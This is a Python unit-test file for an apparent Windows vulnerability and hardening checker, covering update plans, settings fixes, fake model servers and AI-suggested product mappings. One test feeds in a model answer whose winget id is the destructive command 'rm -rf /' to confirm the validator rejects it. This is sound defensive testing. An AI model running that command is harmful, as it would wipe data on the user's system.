    PY = {'product': 'Python 3.14.6 (64-bit)', 'component': 'app', 'confidence': 'mapped',
          'winget_id': 'Python.Python.3.14', 'cves': ['CVE-2026-1111'],
          'steps': ['Run the command in a terminal.', 'Install the current Python 3.14 from python.org.']}

    def test_plan_entries(self):
        a = actions.plan_action(self.PY)
        self.assertEqual(a['run'], [(self.PY['product'], fix_matrix.winget_command('Python.Python.3.14'))])
        self.assertFalse(a['admin'])
        self.assertEqual(a['open'], ('Open python.org', 'https://python.org', ''))
        dotnet = dict(self.PY, winget_id='', steps=['Install the current .NET 8.0 runtime from '
                                                    'dotnet.microsoft.com/download.'])
        a = actions.plan_action(dotnet)
        self.assertEqual((a['run'], a['open'][0], a['open'][1]),
                         ([], 'Open dotnet.microsoft.com', 'https://dotnet.microsoft.com/download'))
        windows = {'product': 'Windows 11', 'component': 'os', 'confidence': 'mapped',
                   'command': 'Start-Process ms-settings:windowsupdate', 'cves': ['CVE-2026-2222']}
        self.assertEqual(actions.plan_action(windows), {'run': [], 'admin': False, 'caution': '',
                                                        'open': actions.WINDOWS_UPDATE})
        named = dict(self.PY, confidence='name', steps=["Update it from the vendor's site."],
                     cves=['not-a-cve', 'CVE-2026-3333'])
        a = actions.plan_action(named)
        self.assertEqual(a['run'], [])  # a name-only match is never run
        self.assertEqual(a['open'][1], 'https://nvd.nist.gov/vuln/detail/CVE-2026-3333')

    def test_run_all_is_elevated_and_skips_name_matches(self):
        plan = [self.PY, dict(self.PY, product='Other', confidence='name', winget_id='Other.App'),
                dict(self.PY, product='Git', winget_id='Git.Git')]
        a = actions.run_all_action(plan)
        self.assertTrue(a['admin'])
        self.assertEqual([label for label, _c in a['run']], [self.PY['product'], 'Git'])

    def test_settings(self):
        user_only = actions.setting_action({'id': 'file-extensions', 'title': 'File extensions are shown',
                                            'commands': ['Set-ItemProperty "HKCU:/Software/x" -Name HideFileExt -Value 0']})
        self.assertFalse(user_only['admin'])
        self.assertEqual(user_only['open'][1:], ('control.exe', 'folders'))
        machine = actions.setting_action({'id': 'rdp', 'title': 'Remote Desktop is off', 'caution': 'Disconnects.',
                                          'commands': ['Set-ItemProperty "HKLM:/SYSTEM/x" -Name fDenyTSConnections -Value 1']})
        self.assertTrue(machine['admin'])
        self.assertEqual((machine['open'][1], machine['caution']), ('ms-settings:remotedesktop', 'Disconnects.'))
        updates = actions.setting_action({'id': 'updates-recent', 'title': 'Updated',
                                          'commands': ['Start-Process ms-settings:windowsupdate']})
        self.assertEqual((updates['run'], updates['open']), ([], actions.WINDOWS_UPDATE))
        self.assertEqual(actions.setting_action({'id': 'av-pua', 'commands': []})['open'], actions.WINDOWS_SECURITY)
        self.assertIsNone(actions.setting_action({'id': 'password-length', 'commands': []})['open'])

    def test_malware_and_virus(self):
        here = os.path.abspath(__file__)
        a = actions.malware_action({'category': 'Process', 'path': here})
        self.assertEqual(a['open'], ('Show in Explorer', 'explorer.exe', '/select,"%s"' % here))
        self.assertEqual(a['run'], [])
        gone = {'category': 'Autorun', 'path': os.path.join(os.path.dirname(here), 'no-such-file.exe')}
        self.assertEqual(actions.malware_action(gone)['open'][1], 'ms-settings:startupapps')
        self.assertIsNone(actions.malware_action({'category': 'File'})['open'])
        self.assertEqual(actions.virus_action({})['open'], actions.WINDOWS_SECURITY)

    def test_powershell_script(self):
        script = actions.powershell_script("Bob's PC", [('A', 'winget upgrade --id A'), ('B', 'net accounts')])
        lines = script.splitlines()
        self.assertIn("WinVulCheck: Bob''s PC", lines[0])
        self.assertIn('winget upgrade --id A', lines)
        self.assertIn('net accounts', lines)
        self.assertTrue(any('[2/2] B' in line for line in lines))


class FakeModelServer(BaseHTTPRequestHandler):
    """Answers like LM Studio. Model 'streamer' streams its reasoning and answer, 'broken'
    gets HTTP 500 and 'locked' 401, the rest one JSON answer. With reject_max_tokens set,
    a body carrying max_tokens gets the 400 newer OpenAI models send."""
    requests = []
    reject_max_tokens = False

    def log_message(self, *args):
        pass

    def _send(self, code, data):
        body = json.dumps(data).encode('utf-8')
        self.send_response(code)
        self.send_header('Content-Type', 'application/json')
        self.send_header('Content-Length', str(len(body)))
        self.end_headers()
        self.wfile.write(body)

    def do_GET(self):
        self._send(200, {'data': [{'id': 'qwen'}, {'id': 'gemma'}, {'id': 'text-embedding-nomic-embed-text-v1.5'}]})

    def do_POST(self):
        body = json.loads(self.rfile.read(int(self.headers['Content-Length'])))
        FakeModelServer.requests.append((self.headers.get('Authorization'), body))
        if body['model'] == 'broken':
            return self._send(500, {'error': 'model crashed'})
        if body['model'] == 'locked':
            return self._send(401, {'error': 'bad key'})
        if self.reject_max_tokens and 'max_tokens' in body:
            return self._send(400, {'error': {'message': "Unsupported parameter: 'max_tokens'"}})
        if body['model'] == 'streamer' and body.get('stream'):
            self.send_response(200)
            self.send_header('Content-Type', 'text/event-stream')
            self.end_headers()
            for delta in ({'role': 'assistant'}, {'reasoning_content': 'Which'}, {'reasoning_content': ' one?'},
                          {'content': '{"ok"'}, {'content': ': 2}'}):
                self.wfile.write(b'data: %s\n\n' % json.dumps({'choices': [{'delta': delta}]}).encode('utf-8'))
            self.wfile.write(b'data: [DONE]\n\n')
            return
        self._send(200, {'choices': [{'message': {'content': '<think>which one?</think>{"ok": 1}'}}]})


class AiClients(unittest.TestCase):
    @classmethod
    def setUpClass(cls):
        cls.server = ThreadingHTTPServer(('127.0.0.1', 0), FakeModelServer)
        threading.Thread(target=cls.server.serve_forever, daemon=True).start()
        cls.url = 'http://127.0.0.1:%d' % cls.server.server_address[1]

    @classmethod
    def tearDownClass(cls):
        cls.server.shutdown()
        cls.server.server_close()

    def setUp(self):
        FakeModelServer.requests = []
        FakeModelServer.reject_max_tokens = False

    def test_local_server(self):
        client = ai.make_client('local', self.url + '/v1/', 'qwen')
        self.assertEqual(client.models(), ['gemma', 'qwen'])
        self.assertEqual(client.ask('sys', 'question'), '{"ok": 1}')  # reasoning left out
        auth, body = FakeModelServer.requests[0]
        self.assertIsNone(auth)
        self.assertEqual([m['role'] for m in body['messages']], ['system', 'user'])
        self.assertEqual((body['max_tokens'], body['stream']), (8000, True))

    def test_streamed_answer(self):
        client = ai.make_client('local', self.url, 'streamer')
        seen = []
        client.progress = seen.append
        self.assertEqual(client.ask('sys', 'question'), '{"ok": 2}')
        self.assertEqual(seen[0], 'reasoning, 0 tokens')  # the first chunk carries only the role

    def test_hosted_api_parameters(self):
        FakeModelServer.reject_max_tokens = True
        client = ai.make_client('openai', self.url, 'qwen', 'test-key')
        self.assertEqual(client.ask('sys', 'question', max_tokens=100), '{"ok": 1}')
        self.assertEqual(len(FakeModelServer.requests), 2)
        auth, body = FakeModelServer.requests[1]
        self.assertEqual(auth, 'Bearer test-key')
        self.assertEqual(body['max_completion_tokens'], 100)
        self.assertNotIn('temperature', body)
        with self.assertRaises(ai.ModelError):
            ai.make_client('openai', self.url, 'qwen', '')

    def test_errors_read_well(self):
        with self.assertRaisesRegex(ai.ModelError, 'HTTP 500'):
            ai.make_client('local', self.url, 'broken').ask('s', 'u')
        with self.assertRaisesRegex(ai.ModelError, 'check the API key'):
            ai.make_client('local', self.url, 'locked').ask('s', 'u')
        with self.assertRaisesRegex(ai.ModelError, 'Choose a model'):
            ai.make_client('local', self.url, '').ask('s', 'u')
        with self.assertRaisesRegex(ai.ModelError, 'http://'):
            ai.make_client('local', '127.0.0.1:1234', 'x')
        sock = socket.socket()
        sock.bind(('127.0.0.1', 0))
        port = sock.getsockname()[1]
        sock.close()
        with self.assertRaisesRegex(ai.ModelError, 'Could not reach'):
            ai.OpenAIStyleClient('http://127.0.0.1:%d' % port, 'x', timeout=5).ask('s', 'u')

    def test_claude_without_credentials(self):
        class FakeSdk:
            class AnthropicError(Exception):
                pass

        def no_auth():
            raise TypeError('"Could not resolve authentication method. Expected one of api_key, auth_token"')

        client = object.__new__(ai.AnthropicClient)  # no SDK needed for the error handling
        client._sdk = FakeSdk
        with self.assertRaisesRegex(ai.ModelError, 'ant auth login'):
            client._call(no_auth)
        with self.assertRaises(TypeError):
            client._call(lambda: len(None))

    def test_claude_request_options(self):
        beta, kw = ai.claude_request(ai.DEFAULT_CLAUDE_MODEL, 'sys', 'question')
        self.assertTrue(beta)
        self.assertEqual((kw['system'], kw['messages']), ('sys', [{'role': 'user', 'content': 'question'}]))
        self.assertEqual(kw['betas'], ['server-side-fallback-2026-07-01'])
        self.assertEqual(kw['fallbacks'], 'default')
        self.assertEqual(kw['output_config'], {'effort': 'medium'})
        beta, kw = ai.claude_request('claude-sonnet-4-6', 's', 'u')
        self.assertFalse(beta)
        self.assertEqual(kw['output_config'], {'effort': 'medium'})
        self.assertNotIn('betas', kw)
        beta, kw = ai.claude_request('claude-haiku-4-5', 's', 'u')
        self.assertFalse(beta)
        self.assertNotIn('output_config', kw)


class StubModel:
    label = 'stub model'

    def __init__(self, answer):
        self.answer, self.prompts = answer, []

    def ask(self, system, user):
        self.prompts.append(user)
        return self.answer


class AiMapping(unittest.TestCase):
    CVES = [cfg_cve('CVE-9', ('cpe:2.3:a:acme:widget_pro:*:*:*:*:*:*:*:*', {'ee': '4.0'})),
            cfg_cve('CVE-8', ('cpe:2.3:a:acme:widget_pro_sync_plugin:*:*:*:*:*:*:*:*', {'ee': '9.0'})),
            cfg_cve('CVE-L', ('cpe:2.3:a:acme:widget_pro_' + 'x' * 80 + ':*:*:*:*:*:*:*:*', {'ee': '9.0'}))]
    ITEM = app('Widget Pro 3.2 (x64)', '3.2.0', 'Acme Inc.')

    def test_only_offered_names_and_known_winget_ids_are_kept(self):
        client = StubModel('{"names": ["acme:widgetpro", "ACME:WidgetPro", "acme:made_up"], '
                           '"winget_id": "Acme.WidgetPro", "reason": "Same program."}')
        s = ai.suggest_mapping(client, MemoryStore(self.CVES), self.ITEM,
                               lookup=lambda wid: (wid == 'Acme.WidgetPro', 'Widget Pro'))
        self.assertEqual(s['candidates'], 2)  # the 80+ character name is not offered
        self.assertIn('acme:widgetprosyncplugin (1)', client.prompts[0])
        self.assertEqual(s['names'], ['acme:widgetpro'])
        self.assertEqual(s['rejected_names'], ['acme:made_up'])
        self.assertEqual((s['winget'], s['winget_name']), ('Acme.WidgetPro', 'Widget Pro'))
        entry = s['entry']
        self.assertEqual(entry['names'], [['acme', 'widgetpro']])
        self.assertEqual(entry['winget'], 'Acme.WidgetPro')
        self.assertTrue(re.search(entry['match'], 'widget pro 3.2 (x64)'))
        self.assertFalse(re.search(entry['match'], 'widget professional'))
        self.assertIn('stub model', entry['source'])

    def test_bad_winget_ids_are_left_out(self):
        store = MemoryStore(self.CVES)
        s = ai.suggest_mapping(StubModel('{"names": [], "winget_id": "rm -rf /"}'), store, self.ITEM,
                               lookup=lambda wid: (True, 'x'))
        self.assertIn('not a valid winget id', s['winget_note'])
        self.assertIsNone(s['entry'])
        s = ai.suggest_mapping(StubModel('{"names": ["acme:widgetpro"], "winget_id": "Acme.Nope"}'), store,
                               self.ITEM, lookup=lambda wid: (False, ''))
        self.assertIn('winget does not know', s['winget_note'])
        self.assertEqual(s['entry']['winget'], '')

    def test_no_candidates_means_no_question(self):
        client = StubModel('{}')
        s = ai.suggest_mapping(client, MemoryStore(self.CVES), app('Zzqx', '1.0'))
        self.assertEqual((s['candidates'], s['entry'], client.prompts), (0, None, []))
        with self.assertRaises(ai.ModelError):
            ai.suggest_mapping(StubModel('no idea'), MemoryStore(self.CVES), self.ITEM)

    def test_extract_json(self):
        fenced = '''Sure.
```json
{"names": ["a:b"]}
```'''
        self.assertEqual(ai.extract_json(fenced), {'names': ['a:b']})
        self.assertEqual(ai.extract_json('<think>maybe {"x": 0}</think>{"y": 1}'), {'y': 1})
        for bad in ('no idea', '{"a": }'):
            with self.assertRaises(ai.ModelError):
                ai.extract_json(bad)

    def test_approved_mapping_reaches_the_matcher(self):
        with tempfile.TemporaryDirectory() as d:
            path = os.path.join(d, 'data', matcher.USER_PRODUCTS_FILE)
            self.assertEqual(matcher.load_user_products(path), [])
            entry = {'match': '^widget pro(?![a-z0-9])', 'names': [['acme', 'widget_pro']], 'winget': 'Old.Id',
                     'update': '', 'line': 1, 'program': 'Widget Pro'}
            matcher.save_user_product(path, entry)
            matcher.save_user_product(path, dict(entry, winget='Acme.WidgetPro'))
            saved = matcher.load_user_products(path)
            self.assertEqual([e['winget'] for e in saved], ['Acme.WidgetPro'])
            try:
                self.assertEqual(matcher.use_user_products(saved), 1)
                r = match(self.CVES, inv(self.ITEM))
                self.assertEqual(ids(r), ['CVE-9'])
                self.assertEqual((r['findings'][0]['confidence'], r['findings'][0]['winget']),
                                 ('confirmed', ['Acme.WidgetPro']))
                matcher.use_user_products(saved)
                self.assertEqual(sum(1 for e in matcher.PRODUCTS if e.get('user')), 1)
                bad = [{'match': '('}, {'match': 'x', 'names': []}, {'names': [['a', 'b']]},
                       {'match': 'y', 'names': [['a']]}]
                self.assertEqual(matcher.use_user_products(bad), 0)
            finally:
                matcher.use_user_products([])
        self.assertFalse(any(e.get('user') for e in matcher.PRODUCTS))


class AiMisc(unittest.TestCase):
    @unittest.skipUnless(os.name == 'nt', 'DPAPI is Windows only')
    def test_key_encryption_round_trip(self):
        blob = ai.protect_key('sk-test-123')
        self.assertNotIn('sk-test', blob)
        self.assertEqual(ai.unprotect_key(blob), 'sk-test-123')

    def test_settings_round_trip(self):
        with tempfile.TemporaryDirectory() as d:
            s = ai.load_settings(d)
            self.assertEqual((s['provider'], s['anthropic']), ('local', {}))
            s['provider'] = 'openai'
            s['openai'] = {'url': 'https://api.example.com', 'model': 'm'}
            ai.save_settings(d, s)
            again = ai.load_settings(d)
            self.assertEqual((again['provider'], again['openai']['model']), ('openai', 'm'))

    def test_redact(self):
        home = os.path.expanduser('~')
        text = ai.redact('Found in %s on %s.' % (os.path.join(home, 'Downloads', 'a.exe'), platform.node()))
        self.assertNotIn(home, text)
        self.assertIn('%USERPROFILE%', text)
        if len(platform.node()) > 2:
            self.assertNotIn(platform.node(), text)

    def test_explain_prompt_uses_report_facts(self):
        entry = {'product': 'Widget Pro', 'installed_version': '3.2.0', 'target_version': '4.0', 'cve_count': 2,
                 'worst_severity': 'High', 'kev_count': 1, 'command': 'winget upgrade --id Acme.WidgetPro',
                 'cves': ['CVE-9', 'CVE-7']}
        findings = [{'cve_id': 'CVE-9', 'severity': 'High', 'kev': True, 'description': 'Heap overflow.'}]
        text = ai.explain_plan_prompt(entry, findings)
        self.assertIn('CVE-9, High, exploited: Heap overflow.', text)
        self.assertIn('CVE-7, unknown severity', text)
        self.assertIn('winget upgrade --id Acme.WidgetPro', text)


try:
    from wvs import gui
except ImportError:  # Python built without tkinter
    gui = None


@unittest.skipIf(gui is None, 'tkinter not available')
class Window(unittest.TestCase):
    RESULT = {
        'vulnerabilities': {
            'findings': [{'severity': 'Critical', 'kev': True}, {'severity': 'High'}, {'severity': 'Low'}],
            'plan': [{'confidence': 'confirmed'}, {'confidence': 'name'}],
        },
        'virus': {'defender': {'enabled': True, 'realtime': False}, 'detections': [{}, {}],
                  'findings': [{'severity': 'High', 'title': 'Unresolved detection: X',
                                'detail': 'C:\\bad.exe', 'fix': 'Remove it.'}]},
        'malware': {'findings': [{'severity': 'Info', 'title': 'noise'},
                                 {'severity': 'Medium', 'category': 'Process', 'title': 'odd', 'fix': 'Look.'}]},
        'hardening': [
            {'status': 'pass', 'severity': 'High', 'title': 'ok', 'current': 'On'},
            {'status': 'fail', 'severity': 'Critical', 'title': 'Firewall is on', 'current': 'Off',
             'why': 'Blocks inbound.', 'steps': ['Turn it on.'], 'commands': ['Set-NetFirewallProfile -Enabled True']},
            {'status': 'warn', 'severity': 'High', 'title': 'AutoPlay is off', 'current': 'On',
             'caution': 'USB drives no longer open by themselves.'},
        ],
    }

    def test_summary_figures(self):
        s = gui.summarize(self.RESULT)
        self.assertEqual(s['vuln'], {'total': 3, 'critical': 1, 'high': 1, 'kev': 1, 'products': 1})
        self.assertEqual(s['virus'], {'on': True, 'realtime': False, 'unresolved': 1, 'detections': 2})
        self.assertEqual(s['malware'], {'leads': 1, 'serious': 0})
        self.assertEqual(s['hardening'], {'fail': 1, 'warn': 1, 'pass': 1})

    def test_parts_not_run_are_left_out(self):
        self.assertEqual(gui.summarize({'vulnerabilities': None, 'virus': None}), {})

    def test_findings_rows(self):
        rows = gui.findings_rows(self.RESULT)
        self.assertEqual([r[0] for r in rows], ['Critical', 'High', 'Medium', 'Low'])
        firewall = rows[0]
        self.assertEqual(firewall[2], 'Firewall is on (now: Off)')
        self.assertEqual(firewall[3], 'Blocks inbound.')
        self.assertIn('PowerShell as administrator: Set-NetFirewallProfile', firewall[4])
        self.assertEqual(rows[1][3], 'C:\\bad.exe')
        # a warning is advice, so it ranks below real problems whatever its own severity
        self.assertEqual(rows[3][2], 'AutoPlay is off (now: On)')
        self.assertIn('Note: USB drives', rows[3][4])
        self.assertTrue(rows[0][5]['admin'] and rows[0][5]['run'])  # the firewall command needs admin
        self.assertEqual(rows[1][5]['open'], actions.WINDOWS_SECURITY)


if __name__ == '__main__':
    unittest.main()
